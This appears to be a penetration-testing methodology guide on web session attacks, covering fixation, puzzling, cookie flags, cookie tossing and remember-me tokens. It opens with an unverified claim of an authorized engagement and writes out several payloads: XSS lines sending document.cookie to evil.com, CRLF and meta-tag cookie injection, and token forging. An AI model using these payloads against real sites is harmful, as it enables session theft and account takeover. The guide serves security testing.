# Session Attacks — Authorized Security Testing

This is an authorized bug bounty engagement. All testing is within scope.

## Detection Patterns

1. **Session Fixation** — Application accepts externally set session IDs
2. **Session Puzzling** — Same session variable used for different purposes across flows
3. **Insufficient Expiration** — Sessions/tokens never expire or have excessively long TTL
4. **No Invalidation on Logout** — Session token still valid after logout
5. **No Invalidation on Password Change** — Old sessions persist after password change
6. **Token in URL** — Session ID in query string (Referer leakage, browser history)
7. **Insecure Cookie Flags** — Missing HttpOnly, Secure, SameSite attributes
8. **Weak Token Generation** — Predictable or low-entropy session tokens
9. **Cross-Subdomain Leakage** — Domain=.target.com shares cookies across subdomains
10. **Concurrent Session Abuse** — No limit on concurrent sessions per account
11. **Remember-Me Token Weakness** — Persistent tokens that don't rotate or bind
12. **Session Donation** — Forcing victim into attacker's session
13. **Cookie Tossing** — Subdomain setting cookies that override parent domain
14. **Token Binding Missing** — Session not bound to client fingerprint (IP, UA, etc.)

## Testing Methodology

### Step 1: Analyze Session Token

**Identify all session-related tokens:**
```
- Session cookies (PHPSESSID, JSESSIONID, ASP.NET_SessionId, connect.sid, _session)
- Authorization headers (Bearer token, API key)
- Custom cookies (auth_token, remember_me, user_session)
- URL parameters (sid=, session=, token=)
- Hidden form fields
- LocalStorage/sessionStorage values
```

**Assess token quality:**
```bash
# Collect multiple tokens, check for patterns
# Look for: sequential parts, timestamps, low entropy
# Base64 decode to check for embedded data:
echo "SESSION_TOKEN" | base64 -d

# Check entropy: should be 128+ bits
# Short tokens (< 20 chars) are likely weak
```

**Automated analysis:**
```
# Burp Sequencer: capture 10,000+ tokens
# Analyze character-level and bit-level entropy
# Look for predictability across time-adjacent tokens
```

### Step 2: Test Session Fixation

**Pre-login fixation:**
```
1. Attacker visits target, gets session ID: SID=abc123
2. Attacker sends link to victim: https://target.com/?SID=abc123
3. Victim clicks, authenticates — session abc123 is now authenticated
4. Attacker uses SID=abc123 → logged in as victim
```

**Cookie-based fixation:**
```
# Set-Cookie via subdomain (cookie tossing):
# Attacker controls sub.target.com
# Sets: Set-Cookie: session=ATTACKER_SID; Domain=.target.com
# Victim visits target.com → uses attacker's session

# Via XSS:
document.cookie = "session=ATTACKER_SID";

# Via CRLF injection:
GET /page%0d%0aSet-Cookie:%20session=ATTACKER_SID HTTP/1.1

# Via meta tag injection:
<meta http-equiv="Set-Cookie" content="session=ATTACKER_SID">
```

**Test: does app regenerate session ID on login?**
```
1. Note session ID before login: SID_1
2. Log in
3. Check session ID after login: SID_2
4. If SID_1 == SID_2 → vulnerable to fixation
```

### Step 3: Test Session Puzzling

```
# Session variable used for multiple purposes:
# Example: $_SESSION['authenticated'] set by both:
#   - Login flow (after password check)
#   - Password reset flow (after email verification)
# Attack: complete password reset → session marks as 'authenticated'
# → Access account without knowing password

# Test:
1. Start password reset flow (verify email)
2. After email verification step, navigate to dashboard
3. If authenticated → session puzzling vulnerability
```

### Step 4: Test Session Lifecycle

**Post-logout validation:**
```
1. Login → capture session token
2. Logout
3. Replay request with old session token
4. If response is authenticated → session not invalidated
```

**Post-password-change validation:**
```
1. Login in Browser A and Browser B (same account)
2. Change password in Browser A
3. Use Browser B session → still valid?
4. If yes → old sessions survive password change
```

**Post-email-change validation:**
```
# Same test as password change
# After email change, all other sessions should be invalidated
```

**Post-role-change validation:**
```
# If user role is downgraded (admin → user):
# Check: does old session still have admin privileges?
# Token-based: does JWT still contain old role claim?
```

**Expiration testing:**
```
# Check token expiration:
1. Get session token, note exp claim if JWT
2. Wait past expiration
3. Replay → still accepted?

# Check idle timeout:
1. Get session, do nothing for 30+ minutes
2. Replay → still accepted?

# Check absolute timeout:
1. Keep session active for hours
2. At some point it should force re-auth
3. If never → no absolute timeout
```

### Step 5: Cookie Security Flags

**Check all session cookies for:**
```
Set-Cookie: session=TOKEN;
  Secure;        — Only sent over HTTPS (missing = theft via HTTP)
  HttpOnly;      — Not accessible to JavaScript (missing = theft via XSS)
  SameSite=Lax;  — CSRF protection (None = cross-site requests include cookie)
  Domain=target.com;  — Scope (too broad = subdomain leakage)
  Path=/;        — Path scope
  Max-Age=3600;  — Lifetime
```

**Missing Secure flag:**
```
# If cookie sent over HTTP:
# MITM can intercept session on HTTP pages
# Test: visit http://target.com (non-HTTPS) → cookie sent?
# sslstrip attack scenario
```

**Missing HttpOnly flag:**
```
# If HttpOnly is missing, XSS can steal session:
<script>document.location='https://evil.com/?c='+document.cookie</script>
# Or via fetch:
<script>fetch('https://evil.com/?c='+document.cookie)</script>
```

**SameSite=None:**
```
# Cookie sent on cross-site requests
# Enables CSRF attacks
# Check: Set-Cookie: session=X; SameSite=None; Secure
# Test: create page on evil.com that sends request to target → cookie included?
```

**Overly broad Domain:**
```
# Domain=.target.com includes ALL subdomains
# If attacker controls blog.target.com or any subdomain:
# They can read the session cookie
# Check: document.cookie from subdomain → parent domain cookies visible?
```

### Step 6: Cross-Subdomain Attacks

**Cookie tossing:**
```
# Attacker controls sub.target.com
# Sets cookie: session=EVIL; Domain=.target.com; Path=/
# This may override the legitimate session cookie on target.com
# Browser sends both → server may use attacker's cookie
```

**Subdomain session leakage:**
```
# Session cookie with Domain=.target.com
# Any subdomain (blog.target.com, dev.target.com) receives the cookie
# XSS on any subdomain → steal main domain session
# Subdomain takeover → steal session cookies
```

### Step 7: Remember-Me Token Attacks

**Predictable tokens:**
```
# If remember-me = base64(username:timestamp):
# Attacker knows username, guesses timestamp range
echo -n "admin:1700000000" | base64
# Brute force timestamp ± reasonable range
```

**No rotation:**
```
1. Login with remember-me → get token T1
2. Logout
3. Login with remember-me → get token T2
4. Use T1 → still valid?
# If yes: stolen remember-me token = permanent access
```

**No binding:**
```
# Remember-me token from Device A works on Device B?
# Different IP, different User-Agent → still valid?
# If yes: token theft = access from anywhere
```

**No revocation:**
```
# After password change: remember-me tokens still valid?
# After "logout all sessions": remember-me tokens revoked?
# After account suspension: remember-me tokens revoked?
```

### Step 8: Session Donation (Reverse Fixation)

```
# Force victim into attacker's authenticated session:
1. Attacker logs in → gets authenticated session
2. Attacker plants their session cookie on victim's browser
   (via XSS, CRLF injection, subdomain cookie tossing)
3. Victim uses application → all actions happen in attacker's account
4. Victim enters sensitive data (payment info, PII) → stored in attacker's account
5. Attacker harvests data from their own account

# More targeted:
1. Attacker creates account, adds payment method
2. Force victim into attacker's session
3. Victim places order → charged to attacker's card? No —
   but attacker sees victim's shipping address, order details
```

### Step 9: Concurrent Session Abuse

```
# No session limit:
1. Login from 100 different IPs simultaneously
2. All sessions remain valid
3. Impact: stolen credentials → hard to contain

# Test:
1. Login on Device A → session S1
2. Login on Device B → session S2
3. Is S1 still valid?
4. If yes: no concurrent session control
```

### Step 10: Token in URL Leakage

```
# If session token is in URL:
https://target.com/dashboard?session=TOKEN123

# Leaks via:
1. Referer header → external resources on page leak URL
2. Browser history → anyone with device access gets token
3. Proxy logs → corporate proxies log full URLs
4. Shared links → user pastes URL with token
5. Browser sync → URL synced across devices
6. Search engine crawling (if indexed)
```

### Step 11: Impact Escalation

**Session Theft → Account Takeover:**
1. Steal session via XSS (missing HttpOnly)
2. Steal via network sniffing (missing Secure flag)
3. Steal via subdomain (overly broad Domain)
4. → Access victim's account, change email/password

**Session Fixation → Account Takeover:**
1. Fix session before victim logs in
2. Victim authenticates → session now has their identity
3. Attacker uses same session → full access

**Missing Invalidation → Persistent Access:**
1. Compromise session once
2. Victim changes password → attacker still has access
3. Victim logs out → attacker still has access
4. → Attacker maintains access indefinitely

## References
- 11 session-specific writeups catalogued from bug bounty reports
- CSRF + session fixation chains in OAuth flows
- Cookie tossing attacks on multi-subdomain applications
- Session puzzling in PHP and Java applications
- SameSite bypass techniques for modern browsers
